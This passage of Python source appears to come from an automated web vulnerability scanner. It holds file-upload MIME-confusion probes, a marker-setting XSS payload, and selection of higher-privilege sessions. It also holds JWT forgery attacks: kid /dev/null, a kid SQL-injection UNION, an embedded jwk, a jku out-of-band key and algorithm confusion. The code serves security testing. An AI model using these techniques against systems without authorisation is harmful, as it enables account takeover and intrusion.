                 resp1.text or "", bool(passed and supported), reason, source=f"{attack}_diff")
    att["identity_used"] = identity
    if repeat_error:
        att["repeat_error"] = repeat_error
    att.update(_verdict_attempt_fields(verdict))
    attach_att(att, ev_ref=act1_ref or after_ref, ev_refs=ev_refs, log_path=act1_lp, audit_line=act1_ln)
    if not (passed and supported):
        fnd_t2 = _t2_finding_for(
            task, verdict, attack=attack, endpoint=endpoint, method=method,
            reason=reason, evidence_ref=act1_ref or after_ref, evidence_refs=ev_refs,
            body=((after_body or resp1.text or "") if attack == "mass_assignment" else (resp1.text or "")),
            request_body=req_body_str,
            source=f"harness:state_snapshot_diff:{attack}")
        if fnd_t2 is not None:
            _project_assert_fields(att, fnd_t2)
        _append_attempt(att, attempts_out)
        return fnd_t2
    return _commit_confirmed_finding(
        task, [att], attempts_out, attack=attack, endpoint=endpoint, method=method,
        title=(_state_title(task, reason, resp1.status_code, after_body or resp1.text, identity)
               if attack == "state_change" else f"{attack}：{endpoint}（{reason[:80]}）"),
        model_evidence=json.dumps({"before": (before_body or "")[:240], "after": (after_body or resp1.text or "")[:240]}, ensure_ascii=False),
        request={"method": method, "url": endpoint, "body": req_body_str},
        response_short=(resp1.text or after_body or ""), evidence_ref=act1_ref or after_ref, evidence_refs=ev_refs,
        source=f"harness:state_snapshot_diff:{attack}", reason=reason, verdict=verdict,
    )


# 原语 3：参数差分（SQLi 布尔 / SSTI 算术 / 畸形报错 / 存储与浏览器 XSS）
_UPLOAD_FIELD_HINTS = (
    "file", "upload", "attachment", "attach", "document", "doc", "image",
    "avatar", "photo", "media", "blob", "asset",
)


def _upload_file_field(task):
    """从请求契约/字段名语义定位文件字段；找不到时取首个 body 字段。"""
    t = task if isinstance(task, dict) else {}
    rc = t.get("request_contract") if isinstance(t.get("request_contract"), dict) else {}
    fields = contracts.sanitize_param_names(rc.get("file_fields") or ())
    if fields:
        return fields[0]
    body = contracts.sanitize_param_names(rc.get("body_params") or ())
    for hint in _UPLOAD_FIELD_HINTS:
        for fld in body:
            low = str(fld).lower()
            if hint == low or hint in low:
                return fld
    return body[0] if body else "file"


def _upload_probe_failure(task, runtime, code, reason, *, attempts_out=None):
    att = runtime["harness_attempt_fn"](
        task, str(task.get("method") or "POST").upper(),
        str(task.get("endpoint") or ""), "", None, "", False, reason,
        source="upload_probe")
    att.update(source="upload_probe", assert_error=code, assert_reason=reason,
               assert_state="not_evaluated", assert_passed=False,
               assert_supported=False, assert_tier=None)
    _append_attempt(att, attempts_out)
    return None


def _run_upload_probe(task, runtime, *, attempts_out=None):
    """受控文本样本上传 + 同源回读（不投递可执行载荷、不覆盖既有文件）。"""
    if os.environ.get("FX_UPLOAD_PROBE", "1") == "0":
        return _upload_probe_failure(
            task, runtime, "upload_probe_disabled",
            "文件上传探针已由 FX_UPLOAD_PROBE=0 关闭", attempts_out=attempts_out)
    endpoint = str(task.get("endpoint") or "")
    method = str(task.get("method") or "POST").upper()
    if not endpoint or method not in contracts.WRITE_METHODS:
        return _upload_probe_failure(
            task, runtime, "upload_probe_method_unsupported",
            "文件上传探针需要写方法端点", attempts_out=attempts_out)
    rundir = runtime.get("rundir")
    req_fn = runtime["request_fn"]
    audit_fn = runtime["audit_fn"]
    attach_att = runtime["attach_audit_fn"]
    mk_att = runtime["harness_attempt_fn"]

    file_field = _upload_file_field(task)
    nonce = uuid.uuid4().hex[:10]
    marker = "parallaxup" + nonce
    filename = "parallax_probe_%s.txt" % nonce
    content = "parallax controlled upload sample\n%s\n" % marker
    rc = task.get("request_contract") if isinstance(task.get("request_contract"), dict) else {}
    extra_fields = [
        f for f in contracts.sanitize_param_names(rc.get("body_params") or ())
        if f != file_field
    ][:6]
    data = {f: "parallax" for f in extra_fields}
    request_desc = json.dumps(
        {"file_field": file_field, "filename": filename, "fields": list(data)},
        ensure_ascii=False)
    try:
        w = req_fn(method, endpoint, files={file_field: (filename, content, "text/plain")},
                   data=data, timeout=10, allow_redirects=False)
    except Exception as exc:                                      # noqa: BLE001
        return _upload_probe_failure(
            task, runtime, "upload_request_error",
            "上传请求异常：%s" % type(exc).__name__, attempts_out=attempts_out)
    w_st = getattr(w, "status_code", None)
    w_ref, w_ln, w_lp = audit_fn(
        rundir, method=method, url=endpoint, request_body=request_desc,
        status=w_st, body=(getattr(w, "text", None) or "")[:600],
        identity=getattr(w, "identity_used", None), source="upload_probe",
        extra={"phase": "write", "file_field": file_field, "filename": filename})
    if not _is_write_accepted_response(w, endpoint):
        att = mk_att(task, method, endpoint, request_desc, w_st,
                     getattr(w, "text", None) or "", False,
                     "上传请求未成功（HTTP %r）" % w_st, source="upload_probe")
        attach_att(att, ev_ref=w_ref, ev_refs=[w_ref] if w_ref else None,
                   log_path=w_lp, audit_line=w_ln)
        _append_attempt(att, attempts_out)
        return None

    best = None
    filename_only = None
    readback_urls = _prune_action_readback(
        discover_readback_candidates(
            task, endpoint, write_resp=w, runtime=runtime, allow_static=True),
        task, endpoint, always=True)[:6]
    for url in readback_urls:
        body, st, ref, ct = _read_snapshot_text(
            req_fn, audit_fn, rundir, url, "upload_probe_readback")
        if not (isinstance(st, int) and 200 <= st < 300):
            continue
        page = {"url": url, "body": body or "", "status": st, "ref": ref or "",
                "content_type": ct or ""}
        if marker in (body or ""):
            best = page
            break
        if filename_only is None and filename in (body or ""):
            filename_only = page
    if best is None:
        best = filename_only
    if best is None:
        att = mk_att(task, method, endpoint, request_desc, w_st,
                     getattr(w, "text", None) or "", False,
                     "上传被接受但未找到同源可回读样本的页面", source="upload_probe")
        attach_att(att, ev_ref=w_ref, ev_refs=[w_ref] if w_ref else None,
                   log_path=w_lp, audit_line=w_ln)
        _append_attempt(att, attempts_out)
        return None

    read_resp = types.SimpleNamespace(
        status_code=best["status"], text=best["body"],
        headers={"Content-Type": best["content_type"]} if best.get("content_type") else {},
        identity_used=None)
    actor_id = (runtime.get("task_auth") or {}).get("identity_id") or "anonymous"
    ctx = _build_ctx(
        task, actor_id=actor_id, req_method=method, req_url=endpoint,
        req_body=request_desc, resp=read_resp,
        baseline={"actor": actor_id, "url": best["url"], "status": None, "body": ""},
        runtime=runtime,
        extra={"upload_probe": {
            "write_status": w_st,
            "write_accepted": True,
            "readback_status": best["status"],
            "marker": marker,
            "filename": filename,
            "file_field": file_field,
            "readback_url": best["url"],
            "readback_content_type": best.get("content_type") or "",
        }},
    )
    rh_json = json.dumps({"status": best["status"],
                          "content_type": best.get("content_type") or ""},
                         ensure_ascii=False)
    verdict = evidence_assert.assess_evidence(
        "upload", best["body"], request_desc, best["status"], rh_json, context=ctx)
    verdict = _pin_task_resource(verdict, endpoint)
    reason = str(verdict.get("reason") or "")
    supported = bool(verdict.get("supported"))
    att = mk_att(task, method, endpoint, request_desc, w_st, best["body"],
                 bool(verdict.get("passed") and supported), reason,
                 source="upload_probe")
    att.update(_verdict_attempt_fields(verdict))
    attach_att(att, ev_ref=best.get("ref") or w_ref,
               ev_refs=[r for r in (w_ref, best.get("ref")) if r])
    if verdict.get("tier") != evidence_assert.TIER_T2:
        _append_attempt(att, attempts_out)
        return None

    # 当受控纯文本样本确认按原文件名直出回读时，可选执行一次零脚本静态标签 MIME 检查以区分安全纯文本回显与无限制活跃文档直出
    best_path = contracts.url_path(best["url"]).rstrip("/")
    if best_path.lower().endswith("/" + filename.lower()):
        h_nonce = uuid.uuid4().hex[:10]
        h_marker = "parallaxup" + h_nonce
        html_tag = f'<p id="{h_marker}">parallax-upload-mime-check</p>'
        svg_tag = f'<svg xmlns="http://www.w3.org/2000/svg" id="{h_marker}"><desc>parallax-upload-mime-check</desc></svg>'
        active_specs = [
            (f"parallax_probe_{h_nonce}.html", f"<!doctype html>\n{html_tag}\n", "text/html", html_tag),
        ]
        if os.environ.get("FX_MODERN_WEB_PRIMITIVES", "1").strip() != "0":
            active_specs.extend([
                (f"parallax_probe_{h_nonce}.html", f"<!doctype html>\n{html_tag}\n", "image/png", html_tag),
                (f"parallax_probe_{h_nonce}.svg", svg_tag, "image/svg+xml", svg_tag),
                (f"parallax_probe_{h_nonce}.svg", svg_tag, "image/png", svg_tag),
            ])
        ep_org = contracts.url_origin(endpoint)
        for h_filename, h_content, h_mime, h_tag in active_specs:
            h_desc = json.dumps(
                {"file_field": file_field, "filename": h_filename, "mime": h_mime, "fields": list(data)},
                ensure_ascii=False,
            )
            try:
                hw = req_fn(
                    method, endpoint,
                    files={file_field: (h_filename, h_content, h_mime)},
                    data=data, timeout=10, allow_redirects=False,
                )
            except Exception:                                     # noqa: BLE001
                hw = None
            if hw is None or not _is_write_accepted_response(hw, endpoint):
                continue
            hw_st = getattr(hw, "status_code", None)
            hw_ref, hw_ln, hw_lp = audit_fn(
                rundir, method=method, url=endpoint, request_body=h_desc,
                status=hw_st, body=(getattr(hw, "text", None) or "")[:600],
                identity=getattr(hw, "identity_used", None), source="upload_probe",
                extra={"phase": "write_mime_check", "file_field": file_field, "filename": h_filename, "mime": h_mime},
            )
            sibling_url = best["url"][:-len(filename)] + h_filename
            h_urls = list(dict.fromkeys(
                _prune_action_readback(
                    extract_response_readback_urls(
                        endpoint, status=hw_st,
                        headers=dict(getattr(hw, "headers", None) or {}),
                        body=getattr(hw, "text", None) or "",
                    ),
                    task, endpoint, always=True,
                )
                + [sibling_url]
                + _prune_action_readback(
                    discover_readback_candidates(task, endpoint, write_resp=hw, runtime=runtime, allow_static=True),
                    task, endpoint, always=True,
                )[:4]
            ))
            for hu in h_urls:
                if not hu or contracts.url_origin(hu) != ep_org:
                    continue
                hu_path_low = contracts.url_path(hu).rstrip("/").lower()
                if not (hu_path_low.endswith("/" + h_filename.lower()) or hu_path_low.endswith((".html", ".htm", ".svg", ".xhtml", ".shtml"))):
                    continue
                try:
                    hr = req_fn("GET", hu, timeout=10, allow_redirects=False)
                except Exception:                                 # noqa: BLE001
                    continue
                hr_st = getattr(hr, "status_code", None)
                hr_body = getattr(hr, "text", None) or ""
                hr_hdrs = _lower_headers(getattr(hr, "headers", None))
                hr_ct = hr_hdrs.get("content-type", "")
                hr_cd = hr_hdrs.get("content-disposition", "")
                hr_ref, _hrln, _hrlp = audit_fn(
                    rundir, method="GET", url=hu, status=hr_st, body=hr_body[:600],
                    identity=getattr(hr, "identity_used", None), source="upload_probe_readback",
                    extra={"content_type": hr_ct, "content_disposition": hr_cd},
                )
                if not (isinstance(hr_st, int) and 200 <= hr_st < 300):
                    continue
                h_ctx = _build_ctx(
                    task, actor_id=actor_id, req_method=method, req_url=endpoint,
                    req_body=h_desc, resp=hr,
                    baseline={"actor": actor_id, "url": hu, "status": None, "body": ""},
                    runtime=runtime,
                    extra={"upload_probe": {
                        "write_status": hw_st,
                        "write_accepted": True,
                        "readback_status": hr_st,
                        "marker": h_marker,
                        "active_tag": h_tag,
                        "filename": h_filename,
                        "file_field": file_field,
                        "readback_url": hu,
                        "readback_content_type": hr_ct,
                        "readback_content_disposition": hr_cd,
                    }},
                )
                h_rh = json.dumps({"status": hr_st, "content_type": hr_ct}, ensure_ascii=False)
                h_verdict = _pin_task_resource(
                    evidence_assert.assess_evidence("upload", hr_body, h_desc, hr_st, h_rh, context=h_ctx),
                    endpoint,
                )
                if bool(h_verdict.get("passed")) and bool(h_verdict.get("supported")) and h_verdict.get("tier") == evidence_assert.TIER_T3:
                    h_reason = str(h_verdict.get("reason") or "")
                    h_refs = [r for r in dict.fromkeys((w_ref, best.get("ref"), hw_ref, hr_ref)) if r]
                    h_att = mk_att(task, method, endpoint, h_desc, hw_st, hr_body, True, h_reason, source="upload_probe")
                    h_att.update(_verdict_attempt_fields(h_verdict))
                    attach_att(h_att, ev_ref=hr_ref or hw_ref, ev_refs=h_refs, log_path=hw_lp, audit_line=hw_ln)
                    return _commit_confirmed_finding(
                        task, [att, h_att], attempts_out, attack="upload", endpoint=endpoint, method=method,
                        title=f"任意活跃文件上传：{endpoint} 允许直出活跃文档（{h_filename}）",
                        model_evidence=hr_body, request={"method": method, "url": endpoint, "body": h_desc},
                        response_short=hr_body, evidence_ref=hr_ref or hw_ref, evidence_refs=h_refs,
                        source="harness:param_differential:upload", reason=h_reason, verdict=h_verdict,
                        extra_fields={"readback_url": hu},
                    )

    fnd = _t2_finding_for(
        task, verdict, attack="upload", endpoint=endpoint, method=method,
        reason=reason, evidence_ref=best.get("ref") or w_ref,
        evidence_refs=[r for r in (w_ref, best.get("ref")) if r],
        body=best["body"], request_body=request_desc,
        source="harness:param_differential:upload")
    if fnd is not None:
        _project_assert_fields(att, fnd)
    _append_attempt(att, attempts_out)
    return fnd


def _browser_payload(kind):
    nonce = uuid.uuid4().hex[:8]
    value = f"{kind}-{nonce}"
    js = "document.documentElement.dataset.parallaxProof=(document.documentElement.dataset.parallaxProof||'')+','+%r" % value
    return f'<img src=/__parallax_missing__ onerror="{js}">', nonce


def _browser_xss_probe(task, runtime, *, attempts_out=None):
    bjob = runtime.get("browser_job")
    endpoint = tools.normalize_url(task.get("endpoint") or "")
    method = str(task.get("method") or "GET").upper()

    def record_failure(code, reason):
        # A failed baseline is a diagnostic. Keep the task path, omit URL credentials and inputs.
        origin = contracts.url_origin(endpoint)
        target = origin + contracts.url_path(endpoint) if origin else ""
        att = runtime["harness_attempt_fn"](
            dict(task, endpoint=target), method, target, "", None, "", False, reason, source="browser_xss")
        att.update(source="browser_xss", assert_error=code, assert_reason=reason, stop_reason=code,
                   assert_state="not_evaluated", assert_passed=False, assert_supported=False,
                   assert_tier=None, counts_as_target_check=False, endpoint_is_target=False)
        if runtime.get("rundir"):
            ref, line, path = runtime["audit_fn"](
                runtime["rundir"], method=None, url=target, status=None, body="", ok=False,
                source="browser_xss", tool="browser_observe", event="probe_failed",
                extra={"task_id": task["task_id"], "assert_error": code, "reason": reason})
            runtime["attach_audit_fn"](att, ev_ref=ref, log_path=path, audit_line=line)
        _append_attempt(att, attempts_out)

    if bjob is None:
        record_failure("browser_probe_unavailable", "browser job unavailable")
        return None
    task_auth = runtime.get("task_auth") or {}
    writer = task_auth.get("identity_id", "anonymous")
    sessions = task_auth.get("sessions") or {"anonymous": {}}
    stored = method in contracts.WRITE_METHODS
    reader = next((i for i in sessions if i != writer), writer) if stored else writer

    rb_url = _infer_readback_url(task, endpoint) if stored else endpoint
    payload, nonce = _browser_payload("stored" if stored else "dom")
    before_map = {}
    before = {"ok": True, "marker": None, "error": None, "skipped": True}
    if stored:
        pre_urls = _prune_action_readback(
            discover_readback_candidates(task, endpoint, runtime=runtime),
            task, endpoint)[:4]
        for u in pre_urls:
            obs = bjob.observe(u, sessions.get(reader) or {}, "GET")
            if isinstance(obs, dict) and obs.get("ok"):
                before_map[u] = obs
        before = next(iter(before_map.values()), {"ok": False, "marker": None,
                                                  "error": "browser baseline observation failed"})
    else:
        inline_hash_keys = []
        if callable(runtime.get("request_fn")):
            try:
                page_resp = runtime["request_fn"]("GET", endpoint, timeout=8, allow_redirects=True)
                inline_hash_keys = _extract_inline_hash_keys(getattr(page_resp, "text", None) or "")
            except Exception:                                     # noqa: BLE001
                inline_hash_keys = []
        benign_variants = _browser_url_variants(endpoint, "parallax-benign", task, extra_keys=inline_hash_keys)
        if benign_variants:
            before = bjob.observe(benign_variants[0], sessions.get(writer) or {}, "GET")
    if not isinstance(before, dict) or not before.get("ok"):
        error = before.get("error") if isinstance(before, dict) else None
        # Only persist diagnostics produced by _BrowserJob, never arbitrary driver text.
        safe_error = isinstance(error, str) and re.fullmatch(
            r"browser (?:navigation did not return a page|(?:launch|observation) failed \([A-Za-z]+\))", error)
        record_failure("browser_observe_failed", error if safe_error else "browser baseline observation failed")
        return None
    if nonce in str(before.get("marker") or ""):
        record_failure("browser_preexisting_marker", "browser baseline already contains the probe marker")
        return None

    after = {"ok": False, "marker": None, "error": None}
    write_st = None
    after_url = rb_url
    if stored:
        rc = task.get("request_contract") if isinstance(task.get("request_contract"), dict) else {}
        b_params = contracts.sanitize_param_names(rc.get("body_params") or ())
        seed_cands = list(dict.fromkeys(
            contracts.sanitize_param_names(task.get("focus_params") or ())
            + b_params
            + contracts.sanitize_param_names(task.get("need_params") or ())
        ))
        fields = _candidate_stored_write_fields(task, seed_cands, max_fields=3)
        try:
            for fld in fields:
                w, used_enc, audit_body = _send_write_with_contract(
                    runtime["request_fn"], task, method, endpoint, {fld: payload})
                write_st = getattr(w, "status_code", None) if w is not None else None
                if not _is_write_accepted_response(w, endpoint):
                    if w is None or write_st in (301, 302, 303, 307, 308, 401, 403, 406):
                        record_failure("browser_write_stopped", f"浏览器探针未确认写入（HTTP {write_st}），停止后续写入")
                        return None
                    continue
                resp_ptrs = extract_response_readback_urls(
                    endpoint,
                    status=write_st,
                    headers=dict(getattr(w, "headers", None) or {}),
                    body=getattr(w, "text", None) or "",
                )
                cands = _prune_action_readback(
                    discover_readback_candidates(
                        task, endpoint, write_resp=w, runtime=runtime),
                    task, endpoint, keep_urls=resp_ptrs)[:5]
                hit_field = False
                for u in cands:
                    if write_st in (301, 302, 303, 307, 308) and u not in before_map:
                        continue
                    obs = bjob.observe(u, sessions.get(reader) or {}, "GET")
                    pre_obs = before_map.get(u) or {}
                    if isinstance(obs, dict) and obs.get("ok"):
                        if (nonce in str(obs.get("marker") or "")
                                and nonce not in str(pre_obs.get("marker") or "")):
                            after, after_url = obs, u
                            hit_field = True
                            break
                        pre_txt = str(pre_obs.get("text") or "")
                        cur_txt = str(obs.get("text") or "")
                        if nonce in cur_txt or (pre_obs and cur_txt != pre_txt):
                            after, after_url = obs, u
                            hit_field = True
                    if not isinstance(after, dict) or not after.get("ok"):
                        if isinstance(obs, dict):
                            after = obs
                if not isinstance(after, dict) or not after.get("ok"):
                    after_url = resp_ptrs[0] if resp_ptrs else endpoint
                if hit_field:
                    before = before_map.get(after_url, before)
                    break
        except Exception as exc:                                  # noqa: BLE001
            after["error"] = str(type(exc).__name__)
    else:
        for obs_u in _browser_url_variants(endpoint, payload, task, extra_keys=inline_hash_keys):
            obs = bjob.observe(obs_u, sessions.get(reader) or {}, "GET")
            if isinstance(obs, dict) and obs.get("ok") and nonce in str(obs.get("marker") or ""):
                after, after_url = obs, obs_u
                break
            if not isinstance(after, dict) or not after.get("ok"):
                if isinstance(obs, dict):
                    after = obs
                after_url = obs_u

    fresh_before = nonce in str(before.get("marker") or "")
    fresh_after = nonce in str(after.get("marker") or "")
    ev = {
        "before_marker": before.get("marker"), "after_marker": after.get("marker"),
        "before_fresh": fresh_before, "after_fresh": fresh_after,
        "payload": payload, "before_ok": before.get("ok"), "after_ok": after.get("ok"),
        "error": before.get("error") or after.get("error"),
        "fragment_url": after_url,
    }
    verdict = evidence_assert.assess_evidence(
        "browser_xss", "", context=ev,
        proposition={"principal": reader, "action": method, "resource": endpoint},
    )
    passed = bool(verdict.get("passed"))
    reason = str(verdict.get("reason") or "")
    supported = bool(verdict.get("supported"))
    rundir = runtime.get("rundir")
    ev_ref, ev_ln, ev_lp = runtime["audit_fn"](
        rundir, method="GET" if not stored else method, url=after_url or endpoint,
        status=write_st or after.get("status"), body=(after.get("text") or "")[:300],
        identity=reader, source="browser_xss", tool="browser_observe",
        extra={"fresh_before": fresh_before, "fresh_after": fresh_after,
               "payload": payload, "fragment_url": after_url},
    )
    att = runtime["harness_attempt_fn"](
        task, method, endpoint, payload, write_st or after.get("status"),
        (after.get("text") or "")[:200], bool(passed and supported), reason, source="browser_xss",
    )
    att.update(_verdict_attempt_fields(verdict))
    runtime["attach_audit_fn"](att, ev_ref=ev_ref, ev_refs=[ev_ref] if ev_ref else None, log_path=ev_lp, audit_line=ev_ln)
    if not (passed and supported):
        _append_attempt(att, attempts_out)
        return None
    return _commit_confirmed_finding(
        task, [att], attempts_out, attack="xss", endpoint=endpoint, method=method,
        title=("Stored XSS" if stored else "DOM XSS") + f" — {endpoint}",
        model_evidence=(after.get("text") or reason),
        request={"method": method, "url": endpoint, "body": payload, **({"fragment_url": after_url} if after_url else {})},
        response_short=(after.get("text") or ""), evidence_ref=ev_ref,
        evidence_refs=([ev_ref] if ev_ref else []), source="harness:browser_xss",
        reason=reason, verdict=verdict,
        extra_fields={"evidence_kind": "browser_multi_step", **({"fragment_url": after_url} if after_url else {})},
    )


_TECH_SESSION_ESCALATION_ATTACKS = frozenset({
    "sqli", "xss", "cmdi", "ssti", "xxe", "ssrf",
    "path_traversal", "lfi", "upload", "file_upload", "verbose_error",
})


def _observed_2xx_attempt_params(attempts, endpoint: str, method: str) -> tuple[list[str], list[str], str]:
    """仅从同任务已观测到 2xx 响应的真实请求记录中提取查询/正文参数名与编码形态（零盲猜词表）。"""
    ep_origin = contracts.url_origin(endpoint)
    ep_path = contracts.url_path(endpoint).rstrip("/") or "/"
    method_u = str(method or "GET").upper()
    q_found: list[str] = []
    b_found: list[str] = []
    obs_enc = ""
    if not ep_origin or not isinstance(attempts, (list, tuple)):
        return q_found, b_found, obs_enc
    for att in attempts:
        if not isinstance(att, dict):
            continue
        st = att.get("status")
        if not (isinstance(st, int) and not isinstance(st, bool) and 200 <= st < 300):
            continue
        req = att.get("request")
        if not isinstance(req, dict):
            continue
        r_url = str(req.get("url") or "").strip()
        if not r_url or contracts.url_origin(r_url) != ep_origin:
            continue
        if (contracts.url_path(r_url).rstrip("/") or "/") != ep_path:
            continue
        r_m = str(req.get("method") or method_u).upper()
        if r_m != method_u:
            continue
        try:
            for qk, _ in urllib.parse.parse_qsl(urllib.parse.urlsplit(r_url).query, keep_blank_values=True):
                if qk and qk not in q_found:
                    q_found.append(qk)
        except ValueError:
            pass
        for bk in ("json", "data", "body"):
            raw_b = req.get(bk)
            if raw_b in (None, ""):
                continue
            if isinstance(raw_b, dict):
                for k in raw_b:
                    if str(k) not in b_found:
                        b_found.append(str(k))
                if not obs_enc:
                    obs_enc = "form" if bk == "data" else "json"
            elif isinstance(raw_b, str):
                s = raw_b.strip()
                if not s or s.startswith("--"):
                    continue
                if s.startswith("{") and s.endswith("}"):
                    try:
                        parsed_b = json.loads(s)
                    except ValueError:
                        parsed_b = None
                    if isinstance(parsed_b, dict):
                        for k in parsed_b:
                            if str(k) not in b_found:
                                b_found.append(str(k))
                        if not obs_enc:
                            obs_enc = "json"
                        continue
                if "=" in s:
                    for fk, _ in urllib.parse.parse_qsl(s, keep_blank_values=True):
                        if fk and fk not in b_found:
                            b_found.append(fk)
                    if not obs_enc:
                        obs_enc = "form"
    return (
        contracts.sanitize_param_names(q_found),
        contracts.sanitize_param_names(b_found),
        obs_enc,
    )


def _select_higher_priv_tech_session(task, endpoint: str, runtime) -> tuple[str | None, dict]:
    """为非越权技术任务挑选同源更高权限已核验会话（严格禁止越权/状态变更类任务调用）。"""
    import slot_asserts as _sa_hp
    ep_origin = contracts.url_origin(endpoint)
    if not ep_origin or not isinstance(runtime, dict):
        return None, {}
    task_auth = runtime.get("task_auth") if isinstance(runtime.get("task_auth"), dict) else {}
    auth_ctx = runtime.get("auth_context") if isinstance(runtime.get("auth_context"), dict) else {}
    orig_id = str(task_auth.get("identity_id") or "anonymous").strip() or "anonymous"
    merged_sessions = dict(task_auth.get("sessions")) if isinstance(task_auth.get("sessions"), dict) else {}

    for iid, item, hdrs_m, cookies_m in _iter_materialised_origin_identities(auth_ctx, ep_origin):
        if iid not in merged_sessions and (hdrs_m or cookies_m):
            merged_sessions[iid] = {
                "origin": ep_origin, "headers": hdrs_m, "cookies": cookies_m,
                "pin_session": False, "login": item.get("login") or {},
            }

    scored: list[tuple[int, int, str]] = []
    for idx, iid in enumerate(merged_sessions):
        if not iid or iid in ("anonymous", orig_id):
            continue
        sess_entry = merged_sessions.get(iid)
        if not isinstance(sess_entry, dict):
            continue
        if sess_entry.get("origin") and contracts.url_origin(str(sess_entry.get("origin"))) != ep_origin:
            continue
        actor = _actor_dict(iid, runtime, origin=ep_origin)
        if actor.get("conflicts"):
            continue
        role_low = str(actor.get("role") or "").strip().lower()
        if not role_low:
            jwt_role, is_adm = _jwt_role_from_headers(sess_entry.get("headers"))
            role_low = jwt_role or ("admin" if is_adm else "")
        if role_low in _sa_hp._ADMIN_ROLES:
            tier_rank = 0
        elif role_low in ("operator", "ops", "manager", "supervisor", "staff"):
            tier_rank = 1
        elif orig_id == "anonymous":
            tier_rank = 2
        else:
            tier_rank = 3
        scored.append((tier_rank, idx, iid))

    if not scored:
        return None, merged_sessions
    scored.sort()
    return scored[0][2], merged_sessions


def _fetch_same_origin_rsa_pem_candidates(origin: str, iso_fn) -> list[bytes]:
    """D11: 从同源 /.well-known/jwks.json 或 /jwks.json 提取 RSA 公钥 PEM 字节（SPKI + PKCS1）供算法混淆测试。"""
    import base64
    from cryptography.hazmat.primitives import serialization
    from cryptography.hazmat.primitives.asymmetric import rsa

    pems: list[bytes] = []
    if not origin:
        return pems
    for path in ("/.well-known/jwks.json", "/jwks.json"):
        try:
            jr = iso_fn("GET", origin.rstrip("/") + path, timeout=5, allow_redirects=False)
        except Exception:                                         # noqa: BLE001
            continue
        if jr is None or getattr(jr, "status_code", 0) != 200:
            continue
        try:
            jdoc = json.loads(getattr(jr, "text", "") or "")
        except (ValueError, TypeError):
            continue
        keys = jdoc.get("keys") if isinstance(jdoc, dict) and isinstance(jdoc.get("keys"), list) else []
        for k in keys[:2]:
            if not isinstance(k, dict) or str(k.get("kty") or "").upper() != "RSA":
                continue
            n_b64, e_b64 = k.get("n"), k.get("e")
            if not isinstance(n_b64, str) or not isinstance(e_b64, str):
                continue
            try:
                pad_n = n_b64 + "=" * (-len(n_b64) % 4)
                pad_e = e_b64 + "=" * (-len(e_b64) % 4)
                n_int = int.from_bytes(base64.urlsafe_b64decode(pad_n), "big")
                e_int = int.from_bytes(base64.urlsafe_b64decode(pad_e), "big")
                pub = rsa.RSAPublicNumbers(e_int, n_int).public_key()
                pems.append(pub.public_bytes(serialization.Encoding.PEM, serialization.PublicFormat.SubjectPublicKeyInfo))
                pems.append(pub.public_bytes(serialization.Encoding.PEM, serialization.PublicFormat.PKCS1))
            except Exception:                                     # noqa: BLE001
                continue
        if pems:
            break
    return pems


def _run_jwt_keychain_probes(
    task, *, endpoint, method, bare, bare_st, bare_ref, claims,
    iso_fn, audit_fn, mk_att, attach_att, runtime, rundir, attempts_out, extra_ctx_fn,
):
    """D11: JWT 高级密钥链攻击验证（严格双基线：匿名 401/403 + 篡改签名 401/403）。"""
    import base64
    from cryptography.hazmat.primitives import serialization
    from cryptography.hazmat.primitives.asymmetric import rsa

    if method not in ("GET", "HEAD"):
        return None
    bad_tok = outputs.forge_tampered_jwt(claims)
    try:
        bad_r = iso_fn(method, endpoint, headers={"Authorization": "Bearer " + bad_tok}, timeout=8, allow_redirects=False)
    except Exception:                                             # noqa: BLE001
        return None
    bad_st = getattr(bad_r, "status_code", None)
    if bad_st not in (401, 403):
        # 端点连无效签名都放行（或非认证门控），严禁归因密钥链漏洞
        return None
    bad_ref, _, _ = audit_fn(
        rundir, method=method, url=endpoint, status=bad_st, body="",
        identity="forged:bad_sig", source="jwt_keychain", redact_body=True,
        extra={"phase": "bad_sig_control"},
    )

    def _b64u_int(n: int) -> str:
        raw = n.to_bytes((n.bit_length() + 7) // 8, "big")
        return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii")

    candidates: list[tuple[str, str, str | None]] = []
    # 1. kid /dev/null
    candidates.append((
        "kid_dev_null",
        outputs.forge_jwt_advanced(claims, alg="HS256", secret=b"", extra_headers={"kid": "/dev/null"}),
        None,
    ))
    # 2. kid SQLi UNION
    candidates.append((
        "kid_sqli",
        outputs.forge_jwt_advanced(
            claims, alg="HS256", secret=b"parallax_jwt_key",
            extra_headers={"kid": "parallax_nonexistent' UNION SELECT 'parallax_jwt_key'-- "},
        ),
        None,
    ))
    # 3. Embedded jwk
    try:
        e_priv = rsa.generate_private_key(public_exponent=65537, key_size=2048)
        e_nums = e_priv.public_key().public_numbers()
        e_pem = e_priv.private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.PKCS8, serialization.NoEncryption())
        e_jwk = {"kty": "RSA", "use": "sig", "alg": "RS256", "n": _b64u_int(e_nums.n), "e": _b64u_int(e_nums.e)}
        candidates.append((
            "jwk_embedded",
            outputs.forge_jwt_advanced(claims, alg="RS256", extra_headers={"jwk": e_jwk}, rsa_private_pem=e_pem),
            None,
        ))
    except Exception:                                             # noqa: BLE001
        pass
    # 4. jku_oob (本地 OOB 监听器托管 JWKS)
    oob = runtime.get("oob_listener")
    oob_meta_by_tok: dict[str, str] = {}
    if oob is not None and hasattr(oob, "issue_jwks_token"):
        try:
            j_info = oob.issue_jwks_token(str(task.get("task_id") or "jwt_jku"))
            j_tok = outputs.forge_jwt_advanced(
                claims, alg="RS256",
                extra_headers={"jku": j_info["jwks_url"], "kid": j_info["kid"]},
                rsa_private_pem=j_info["private_pem"],
            )
            oob_meta_by_tok[j_info["token"]] = j_tok
            candidates.append(("jku_oob", j_tok, j_info["token"]))
        except Exception:                                         # noqa: BLE001
            pass
    # 5. RS256 -> HS256 同源 JWKS 公钥混淆
    ep_origin = contracts.url_origin(endpoint)
    for pem_b in _fetch_same_origin_rsa_pem_candidates(ep_origin, iso_fn)[:2]:
        candidates.append((
            "alg_confusion_hs256",
            outputs.forge_jwt_advanced(claims, alg="HS256", secret=pem_b),
            None,
        ))

    for vec, f_tok, oob_tok in candidates:
        try:
            r = iso_fn(method, endpoint, headers={"Authorization": "Bearer " + f_tok}, timeout=8, allow_redirects=False)
        except Exception:                                         # noqa: BLE001
            continue
        r_st = getattr(r, "status_code", None)
        if not (isinstance(r_st, int) and 200 <= r_st < 300):
            continue
        oob_hit = False
        oob_refs: list[str] = []
        if vec == "jku_oob" and oob_tok and oob is not None and hasattr(oob, "poll_token"):
            try:
